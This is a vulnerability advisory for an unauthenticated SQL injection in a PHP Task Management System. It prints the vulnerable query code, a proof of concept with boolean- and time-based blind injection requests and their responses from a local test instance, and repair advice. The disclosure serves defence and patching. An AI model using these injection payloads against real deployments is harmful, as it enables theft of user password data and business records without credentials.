# SourceCodester Task Management System using PHP/MySQLi 1.0 /view_project.php?id= SQL injection (Unauthenticated)

# NAME OF AFFECTED PRODUCT(S)

- Task Management System using PHP/MySQLi

## Vendor Homepage

- https://www.sourcecodester.com/php/14615/task-management-system-using-phpmysqli-source-code.html

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- qwer1230011108

## Vulnerable File

- /view_project.php (+/manage_user.php, /manage_task.php, /manage_progress.php)

## VERSION(S)

- 1.0 (current public download, 2026-12)

## Software Link

- https://www.sourcecodester.com/download-code?nid=14615

# PROBLEM TYPE

## Vulnerability Type

- SQL injection (Unauthenticated, boolean-based and time-based blind) — CWE-89

## Root Cause

- A SQL injection vulnerability was found in multiple files of the 'Task Management System using PHP/MySQLi' project. The administrative fragment files are directly web-accessible without any session validation, and interpolate the `id` GET parameter directly into the SQL statement:

```php
// view_project.php:4
$qry = $conn->query("SELECT * FROM project_list where id = ".$_GET['id'])->fetch_array();

// manage_user.php:5
$user = $conn->query("SELECT * FROM users where id =".$_GET['id']);
```

## Impact

- Attackers can extract the full database without any credentials — users table (password material), all project and task records — via blind injection, posing a serious threat to business data and account security.

# DESCRIPTION

- During the security review of "Task Management System using PHP/MySQLi", a critical SQL injection vulnerability was discovered in the administrative fragment files. The `id` parameter is concatenated into queries without parameter binding, and the fragments perform no session validation, making the injection reachable without authentication. Immediate remedial measures are needed.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerability location:

- `id` parameter (GET) of view_project.php, manage_user.php, manage_task.php; `pid` of manage_progress.php

## Payload:

```
GET /view_project.php?id=1 AND 1=1   -> 17635 bytes (TRUE)
GET /view_project.php?id=1 AND 1=2   -> 1047 bytes (FALSE)
GET /view_project.php?id=1 AND SLEEP(5)-- -  -> 5.02s elapsed (time-based)
GET /manage_user.php?id=1 AND SLEEP(5)-- -  -> 5.02s elapsed
```

Local instance http://127.0.0.1:8165/ — no cookies sent, all requests to 127.0.0.1 only. Transcript: `poc.txt` (reproduce: `python -I _tms_poc.py`).

## The following are screenshots of some specific information obtained from testing and running with the verification script:

```bash
    python -I _tms_poc.py
```

![未认证直访 view_project（真实系统页面）](img/f01-view-project-unauth.png)

# Suggested repair

1. **Use prepared statements and parameter binding** for every `id`/`pid` lookup.
2. **Session-protect the fragments**: administrative files must only be included through an authenticated bootstrap, never directly reachable.
3. **Input validation:** cast ids to integers and reject non-numeric input.
4. **Regular security audits** of the shared template family this product derives from.
